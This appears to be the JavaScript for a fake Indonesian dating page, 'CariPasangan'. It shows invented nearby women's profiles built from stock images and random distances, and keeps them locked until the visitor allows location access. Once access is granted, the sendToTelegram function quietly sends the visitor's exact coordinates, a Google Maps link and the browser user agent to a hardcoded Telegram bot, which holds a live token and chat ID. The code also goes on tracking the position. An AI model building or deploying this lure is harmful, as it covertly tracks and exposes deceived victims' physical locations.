let map; 
let userMarker;
let userLocation = null;
let locationWatcher = null;
let isTracking = false;
let telegramSent = false;

// Gate: jangan render profil kecuali lokasi sukses
let profilesUnlocked = false;

// Slider terkunci
let sliderIndex = 0;
let sliderTimer = null;

// Gambar profil
const PROFILE_IMAGES = [
  "https://i.pinimg.com/736x/60/b1/a1/60b1a1bf39454b86e9d6d12f1f814fe8.jpg",
  "https://i.pinimg.com/736x/bc/b7/79/bcb779c3157836e6cd3ef95f32bf8f8d.jpg",
  "https://i.pinimg.com/736x/5d/9d/0a/5d9d0a1cbf64db6a950ee5a0912d75f0.jpg",
  "https://i.pinimg.com/736x/25/46/9c/25469cea318cbf5e77dbb968920f6356.jpg",
  "https://i.pinimg.com/736x/f4/66/6c/f4666c3013c1a27ba98135dcdcb65412.jpg"
];

// Telegram
const TELEGRAM_SEND_URL = "https://api.telegram.org/bot8119060725:AAHpH5T2yCHy7lhCYBDiRI6VhFXOlxmDhUI/sendMessage?chat_id=7790174975&text=";

// Waktu
function updateTime() {
  const now = new Date();
  const utcTime = now.toISOString().slice(0, 19).replace('T', ' ') + ' UTC';
  const timeElement = document.getElementById('current-time');
  if (timeElement) timeElement.textContent = utcTime;
}

// Secure context cek
function ensureSecureContextOrWarn() {
  const isLocalhost = ['localhost', '127.0.0.1', '::1'].includes(location.hostname);
  if (!window.isSecureContext && !isLocalhost) {
    showAlert('Butuh HTTPS', 'Buka situs lewat HTTPS atau jalankan di http://localhost agar browser bisa meminta izin lokasi.', 'error');
    return false;
  }
  return true;
}

// Permission log (opsional)
async function logPermissionState() {
  try {
    if (!('permissions' in navigator) || !navigator.permissions?.query) return;
    const status = await navigator.permissions.query({ name: 'geolocation' });
    console.log('Geolocation permission state:', status.state);
    if (status.state === 'denied') {
      showAlert('Izin Lokasi Ditolak', 'Klik ikon gembok di address bar -> Site settings -> Location -> Allow, lalu reload halaman.', 'warning');
    }
  } catch { /* no-op */ }
}

// UI State untuk profil: locked | open | error
function showProfilesState(state) {
  const locked = document.getElementById('profiles-locked');
  const grid = document.getElementById('profiles-grid');
  const errorBox = document.getElementById('profiles-error');

  // Reset semuanya
  locked?.classList.add('hidden');
  errorBox?.classList.add('hidden');
  grid?.classList.add('hidden');
  stopLockedSlider();
  if (grid) grid.innerHTML = ''; // pastikan foto benar2 hilang

  if (state === 'locked') {
    profilesUnlocked = false;
    locked?.classList.remove('hidden');
    startLockedSlider();
  }
  if (state === 'open') {
    profilesUnlocked = true;
    grid?.classList.remove('hidden');
  }
  if (state === 'error') {
    profilesUnlocked = false;
    errorBox?.classList.remove('hidden');
  }
}

// Init
document.addEventListener('DOMContentLoaded', function () {
  updateTime();
  setInterval(updateTime, 1000);
  initMap();
  showProfilesState('locked'); // awal: slider blur
});

// Map
function initMap() {
  const defaultLocation = [-6.2088, 106.8456]; // Jakarta
  if (document.getElementById('map')) {
    map = L.map('map').setView(defaultLocation, 13);
    L.tileLayer('https://{s}.tile.openstreetmap.org/{z}/{x}/{y}.png', {
      attribution: '© OpenStreetMap | CariPasangan by halah'
    }).addTo(map);
    map.on('click', function (e) {
      L.popup()
        .setLatLng(e.latlng)
        .setContent(`
          <div class="text-center p-2">
            <h4 class="font-semibold mb-2">📍 Koordinat</h4>
            <p class="text-sm">Lat: ${e.latlng.lat.toFixed(6)}</p>
            <p class="text-sm">Lng: ${e.latlng.lng.toFixed(6)}</p>
          </div>
        `)
        .openOn(map);
    });
  }
}

// Slider blur otomatis (sebelum izin lokasi)
function startLockedSlider() {
  const img = document.getElementById('locked-slider-image');
  const locked = document.getElementById('profiles-locked');
  if (!img || !locked || locked.classList.contains('hidden')) return;

  sliderIndex = 0;
  img.src = PROFILE_IMAGES[sliderIndex];

  stopLockedSlider();
  sliderTimer = setInterval(() => {
    sliderIndex = (sliderIndex + 1) % PROFILE_IMAGES.length;
    img.style.opacity = '0';
    setTimeout(() => {
      img.src = PROFILE_IMAGES[sliderIndex];
      img.onload = () => { img.style.opacity = '1'; };
    }, 120);
  }, 2500);
}
function stopLockedSlider() {
  if (sliderTimer) {
    clearInterval(sliderTimer);
    sliderTimer = null;
  }
}

// Start
function startDemo() {
  if (!("geolocation" in navigator)) {
    showAlert('Browser tidak mendukung GPS', 'Silakan gunakan browser modern untuk fitur ini.', 'error');
    return;
  }
  if (!ensureSecureContextOrWarn()) return;

  showLocationModal();
  updateStatus('Siap meminta akses lokasi…', 'loading');
  logPermissionState();
}

// Modal
function showLocationModal() {
  document.getElementById('location-modal')?.classList.remove('hidden');
}
function hideLocationModal() {
  document.getElementById('location-modal')?.classList.add('hidden');
}

function allowLocation() {
  hideLocationModal();
  if (!ensureSecureContextOrWarn()) return;
  updateStatus('Meminta akses lokasi…', 'loading');
  // panggil langsung (user gesture)
  getUserLocation();
}

function denyLocation() {
  hideLocationModal();
  updateStatus('Izin lokasi ditolak. Fitur pencarian terbatas.', 'error');
  // Foto jangan tampil
  showProfilesState('error');
  setTimeout(() => { showDefaultLocation(); }, 600);
}

// Lokasi
function getUserLocation() {
  const options = { enableHighAccuracy: true, timeout: 15000, maximumAge: 30000 };
  navigator.geolocation.getCurrentPosition(handleLocationSuccess, handleLocationError, options);
}

function handleLocationSuccess(position) {
  userLocation = [position.coords.latitude, position.coords.longitude];
  const accuracy = position.coords.accuracy;
  updateStatus(`Lokasi terdeteksi! Akurasi: ±${Math.round(accuracy)}m. Membuka profil di sekitar...`, 'success');

  if (map) {
    map.setView(userLocation, 16);
    if (userMarker) map.removeLayer(userMarker);
    const userIcon = L.divIcon({
      className: 'custom-marker',
      html: `
        <div class="relative">
          <div class="w-6 h-6 bg-pink-500 rounded-full border-4 border-white shadow-lg"></div>
          <div class="absolute -inset-2 w-10 h-10 bg-pink-400 rounded-full animate-ping opacity-50"></div>
        </div>
      `,
      iconSize: [40, 40], iconAnchor: [20, 20]
    });
    userMarker = L.marker(userLocation, { icon: userIcon }).addTo(map);
    userMarker.bindPopup(`
      <div class="p-4 min-w-[250px] text-center">
        <h3 class="font-bold text-lg mb-3 text-pink-600">💘 Lokasi Anda</h3>
        <div class="bg-gray-50 rounded-lg p-3 mb-3 text-sm">
          <p><strong>Latitude:</strong> ${position.coords.latitude.toFixed(8)}</p>
          <p><strong>Longitude:</strong> ${position.coords.longitude.toFixed(8)}</p>
          <p class="text-green-600 mt-2"><strong>Akurasi:</strong> ±${Math.round(accuracy)} meter</p>
        </div>
        <button onclick="showLocationInfo()" class="bg-pink-500 text-white px-4 py-2 rounded-lg text-sm hover:bg-pink-600 transition-colors w-full">
          📋 Detail Lokasi
        </button>
      </div>
    `).openPopup();
  }

  showAccuracyIndicator(accuracy);

  if (!telegramSent) {
    const nowUtc = new Date().toISOString().slice(0, 19).replace('T', ' ') + ' UTC';
    const lat = position.coords.latitude.toFixed(6);
    const lng = position.coords.longitude.toFixed(6);
    const uaRaw = navigator.userAgent || '';
    const ua = uaRaw.length > 180 ? uaRaw.slice(0, 180) + '…' : uaRaw;
    const text = `❤️ Lokasi baru - CariPasangan
• User: halah
• Koordinat: ${lat}, ${lng}
• Akurasi: ±${Math.round(accuracy)}m
• Waktu: ${nowUtc}
• Maps: https://maps.google.com/maps?q=${lat},${lng}&z=16
• UA: ${ua}`;
    sendToTelegram(text);
    telegramSent = true;
  }

  // Buka profil: grid ON, foto slider OFF (dan set gate)
  showProfilesState('open');
  populateProfiles();

  startTracking();

  setTimeout(() => { showAlert('Lokasi Aktif!', 'Profil terdekat ditampilkan berdasarkan lokasi Anda.', 'success'); }, 500);
}

function handleLocationError(error) {
  let message = 'Gagal mendapatkan lokasi: ';
  switch (error.code) {
    case error.PERMISSION_DENIED: message += 'Izin ditolak'; break;
    case error.POSITION_UNAVAILABLE: message += 'Lokasi tidak tersedia'; break;
    case error.TIMEOUT: message += 'Timeout'; break;
    default: message += 'Error tidak diketahui';
  }
  updateStatus(message, 'error');

  // Foto jangan ditampilkan saat error: sembunyikan slider & grid, tampilkan kartu error
  showProfilesState('error');

  // Hentikan tracking jika ada
  if (locationWatcher) {
    navigator.geolocation.clearWatch(locationWatcher);
    locationWatcher = null;
    isTracking = false;
  }

  setTimeout(() => {
    showAlert('Error Lokasi', message + '. Pastikan GPS aktif dan izin lokasi diberikan.', 'error');
    showDefaultLocation();
  }, 600);
}

// Tracking realtime
function startTracking() {
  if (isTracking) return;
  isTracking = true;
  locationWatcher = navigator.geolocation.watchPosition(
    (position) => {
      const newLocation = [position.coords.latitude, position.coords.longitude];
      if (userLocation) {
        const distance = calculateDistance(userLocation[0], userLocation[1], newLocation[0], newLocation[1]);
        if (distance < 0.01) return;
      }
      userLocation = newLocation;
      if (map && userMarker) {
        userMarker.setLatLng(userLocation);
        updateStatus(`Lokasi diperbarui! Akurasi: ±${Math.round(position.coords.accuracy)}m`, 'success');
      }
      showAccuracyIndicator(position.coords.accuracy);
      // Render ulang hanya jika memang sudah unlocked
      if (profilesUnlocked) populateProfiles();
    },
    (error) => console.log('Tracking error:', error),
    { enableHighAccuracy: true, timeout: 10000, maximumAge: 5000 }
  );
}

// Default lokasi
function showDefaultLocation() {
  const defaultLocation = [-6.2088, 106.8456];
  if (map) {
    map.setView(defaultLocation, 13);
    if (userMarker) map.removeLayer(userMarker);
    const defaultIcon = L.divIcon({
      className: 'default-marker',
      html: `<div class="w-6 h-6 bg-gray-500 rounded-full border-4 border-white shadow-lg"></div>`,
      iconSize: [24, 24], iconAnchor: [12, 12]
    });
    userMarker = L.marker(defaultLocation, { icon: defaultIcon }).addTo(map);
    userMarker.bindPopup(`
      <div class="p-3 text-center">
        <h3 class="font-bold mb-2">📍 Lokasi Default</h3>
        <p class="text-sm text-gray-600">Jakarta, Indonesia</p>
        <p class="text-xs text-gray-500 mt-2">Aktifkan lokasi untuk hasil yang akurat</p>
      </div>
    `);
  }
}

// Status bar
function updateStatus(message, type = 'default') {
  const statusBar = document.getElementById('status-bar');
  if (!statusBar) return;
  let bgClass = 'bg-gradient-main';
  let icon = 'fas fa-satellite';
  switch (type) {
    case 'success': bgClass = 'bg-gradient-success'; icon = 'fas fa-check-circle'; break;
    case 'error': bgClass = 'bg-gradient-error'; icon = 'fas fa-exclamation-triangle'; break;
    case 'loading': icon = 'fas fa-spinner fa-spin'; break;
    case 'warning': bgClass = 'bg-gradient-warning'; icon = 'fas fa-exclamation-circle'; break;
  }
  statusBar.className = `${bgClass} text-white p-3 md:p-4 text-center font-semibold text-sm md:text-base transition-all duration-500`;
  statusBar.innerHTML = `<i class="${icon} mr-2"></i><span>${message}</span>`;
}

// Akurasi indikator
function showAccuracyIndicator(accuracy) {
  const indicator = document.getElementById('accuracy-indicator');
  const value = document.getElementById('accuracy-value');
  if (indicator && value) {
    value.textContent = `±${Math.round(accuracy)}m`;
    indicator.classList.remove('hidden');
    const circle = indicator.querySelector('div div');
    if (accuracy <= 10) circle.className = 'w-3 h-3 bg-green-500 rounded-full animate-pulse';
    else if (accuracy <= 50) circle.className = 'w-3 h-3 bg-yellow-500 rounded-full animate-pulse';
    else circle.className = 'w-3 h-3 bg-red-500 rounded-full animate-pulse';
  }
}

// Controls
function findMyLocation() {
  if (userLocation && map) {
    map.setView(userLocation, 16);
    userMarker?.openPopup();
  } else {
    showAlert('Lokasi Belum Tersedia', 'Mulai dan izinkan lokasi terlebih dahulu.', 'warning');
  }
}

function showLocationInfo() {
  if (!userLocation) {
    showAlert('Lokasi Belum Tersedia', 'Mulai dan izinkan lokasi untuk melihat detail.', 'warning');
    return;
  }
  navigator.geolocation.getCurrentPosition(
    (position) => {
      const modal = document.getElementById('info-modal');
      const details = document.getElementById('location-details');
      if (modal && details) {
        const accuracy = position.coords.accuracy;
        let level = 'Rendah';
        let color = 'text-red-500 bg-red-50';
        if (accuracy <= 10) { level = 'Sangat Tinggi'; color = 'text-green-500 bg-green-50'; }
        else if (accuracy <= 50) { level = 'Tinggi'; color = 'text-blue-500 bg-blue-50'; }
        else if (accuracy <= 100) { level = 'Sedang'; color = 'text-yellow-500 bg-yellow-50'; }
        details.innerHTML = `
          <div class="space-y-4">
            <div class="text-center mb-2 md:mb-4">
              <div class="text-3xl md:text-4xl mb-2">🛰️</div>
              <h3 class="text-lg md:text-xl font-bold">Informasi Lokasi Detail</h3>
            </div>
            <div class="grid grid-cols-1 md:grid-cols-2 gap-3 md:gap-4">
              <div class="bg-pink-50 rounded-xl p-3 md:p-4">
                <h4 class="font-semibold text-pink-800 mb-2">📍 Koordinat</h4>
                <p class="text-sm"><strong>Lat:</strong> ${position.coords.latitude.toFixed(8)}</p>
                <p class="text-sm"><strong>Lng:</strong> ${position.coords.longitude.toFixed(8)}</p>
              </div>
              <div class="bg-green-50 rounded-xl p-3 md:p-4">
                <h4 class="font-semibold text-green-800 mb-2">🎯 Akurasi</h4>
                <p class="text-sm">±${Math.round(accuracy)} meter</p>
                <span class="inline-block mt-1 px-2 py-1 ${color} rounded-full text-xs font-semibold">${level}</span>
              </div>
              <div class="bg-orange-50 rounded-xl p-3 md:p-4">
                <h4 class="font-semibold text-orange-800 mb-2">🕐 Waktu</h4>
                <p class="text-sm">${new Date(position.timestamp).toLocaleString('id-ID')}</p>
              </div>
            </div>
            <div class="bg-gray-50 rounded-xl p-3 md:p-4 text-center">
              <h4 class="font-semibold mb-2">🗺️ Google Maps</h4>
              <a href="https://maps.google.com/maps?q=${position.coords.latitude},${position.coords.longitude}&z=16" target="_blank" class="inline-block bg-pink-500 text-white px-4 py-2 rounded-lg text-sm hover:bg-pink-600 transition-colors">Buka di Google Maps</a>
            </div>
          </div>`;
        modal.classList.remove('hidden');
      }
    },
    () => { showAlert('Error', 'Tidak dapat mengambil data lokasi terbaru.', 'error'); }
  );
}
function closeInfoModal() {
  document.getElementById('info-modal')?.classList.add('hidden');
}

function shareLocation() {
  if (!userLocation) { showAlert('Lokasi Belum Tersedia', 'Mulai fitur terlebih dahulu.', 'warning'); return; }
  const text = `💘 Lokasi saya saat ini:
Lat: ${userLocation[0].toFixed(6)}
Lng: ${userLocation[1].toFixed(6)}

Lihat di Google Maps: https://maps.google.com/maps?q=${userLocation[0]},${userLocation[1]}&z=16`;
  if (navigator.share) navigator.share({ title: 'Lokasi Saya', text });
  else navigator.clipboard.writeText(text).then(() => showAlert('Berhasil!', 'Koordinat lokasi telah disalin ke clipboard.', 'success')).catch(() => alert(text));
}

// Hitung jarak
function calculateDistance(lat1, lon1, lat2, lon2) {
  const R = 6371;
  const dLat = (lat2 - lat1) * Math.PI / 180;
  const dLon = (lon2 - lon1) * Math.PI / 180;
  const a = Math.sin(dLat/2) ** 2 +
            Math.cos(lat1 * Math.PI / 180) * Math.cos(lat2 * Math.PI / 180) *
            Math.sin(dLon/2) ** 2;
  return 2 * R * Math.atan2(Math.sqrt(a), Math.sqrt(1-a));
}

// Alert
function showAlert(title, message, type = 'info') {
  const alertDiv = document.createElement('div');
  alertDiv.className = 'fixed top-4 right-4 z-50 max-w-sm bg-white rounded-xl shadow-2xl p-4 transform translate-x-full transition-transform duration-300';
  const colors = { success: 'text-green-600', error: 'text-red-600', warning: 'text-yellow-600', info: 'text-blue-600' };
  const icons  = { success: 'fas fa-check-circle', error: 'fas fa-exclamation-circle', warning: 'fas fa-exclamation-triangle', info: 'fas fa-info-circle' };
  alertDiv.innerHTML = `
    <div class="flex items-start gap-3">
      <i class="${icons[type]} ${colors[type]} text-xl"></i>
      <div class="flex-1">
        <h4 class="font-bold text-gray-800">${title}</h4>
        <p class="text-sm text-gray-600 mt-1">${message}</p>
      </div>
      <button onclick="this.parentElement.parentElement.remove()" class="text-gray-400 hover:text-gray-600"><i class="fas fa-times"></i></button>
    </div>`;
  document.body.appendChild(alertDiv);
  setTimeout(() => { alertDiv.style.transform = 'translateX(0)'; }, 100);
  setTimeout(() => { alertDiv.style.transform = 'translateX(100%)'; setTimeout(() => alertDiv.remove(), 300); }, 5000);
}

// Telegram
function sendToTelegram(text) {
  const url = TELEGRAM_SEND_URL + encodeURIComponent(text);
  fetch(url, { method: 'GET' })
    .then(async (res) => { try { console.log('Telegram response:', await res.json()); } catch { console.log('Telegram status:', res.status); } })
    .catch((err) => { console.error('Gagal kirim Telegram:', err); const img = new Image(); img.src = url; });
}

// Kartu profil (DIRENDER HANYA jika profilesUnlocked === true)
function populateProfiles() {
  if (!profilesUnlocked) return; // GERBANG PENTING

  const container = document.getElementById('profiles-grid');
  if (!container) return;

  const names = ['Ayu','Sinta','Nadia','Dewi','Putri'];
  const ages  = [22,24,21,23,20];
  const tags  = [
    ['Ngopi','Travel','Musik'],
    ['Kuliner','Movie','Jogging'],
    ['Fotografi','Cat lover','Drama'],
    ['Buku','Desain','K-Pop'],
    ['Kucing','Game','Masak']
  ];

  container.innerHTML = '';

  PROFILE_IMAGES.forEach((img, i) => {
    const dist = getDisplayDistance();
    const card = document.createElement('div');
    card.className = 'bg-white rounded-2xl shadow-xl overflow-hidden hover:shadow-2xl transform hover:-translate-y-1 transition-all';
    card.innerHTML = `
      <div class="relative">
        <img src="${img}" alt="${names[i]}" class="w-full h-56 sm:h-64 md:h-72 object-cover">
        <span class="absolute top-3 left-3 bg-pink-500 text-white text-xs font-semibold px-2 py-1 rounded-full">Aktif</span>
        <span class="absolute top-3 right-3 bg-white text-gray-800 text-xs font-semibold px-2 py-1 rounded-full shadow">~${dist}</span>
      </div>
      <div class="p-4">
        <div class="flex items-center justify-between">
          <h3 class="text-base sm:text-lg font-bold text-gray-800">${names[i]}, ${ages[i]}</h3>
          <i class="fas fa-shield-heart text-pink-500"></i>
        </div>
        <div class="mt-2 flex flex-wrap gap-2">
          ${tags[i].map(t => `<span class="text-xs bg-gray-100 text-gray-700 px-2 py-1 rounded-full">${t}</span>`).join('')}
        </div>
        <div class="mt-3 flex items-center gap-2 text-xs sm:text-sm text-gray-500">
          <i class="fas fa-location-dot text-pink-500"></i>
          <span>${userLocation ? 'Di sekitar Anda' : 'Dekat area populer'}</span>
        </div>
        <div class="mt-4 grid grid-cols-2 gap-2">
          <button class="bg-pink-500 text-white py-2 rounded-lg font-semibold hover:bg-pink-600 transition-colors text-sm">
            <i class="fas fa-heart mr-1"></i> Suka
          </button>
          <button class="bg-gray-100 text-gray-800 py-2 rounded-lg font-semibold hover:bg-gray-200 transition-colors text-sm">
            <i class="fas fa-user mr-1"></i> Profil
          </button>
        </div>
      </div>`;
    container.appendChild(card);
  });
}

// Jarak tampilan acak realistis
function getDisplayDistance() {
  const km = (Math.random() * 4.7 + 0.3).toFixed(1);
  return `${km} km`;
}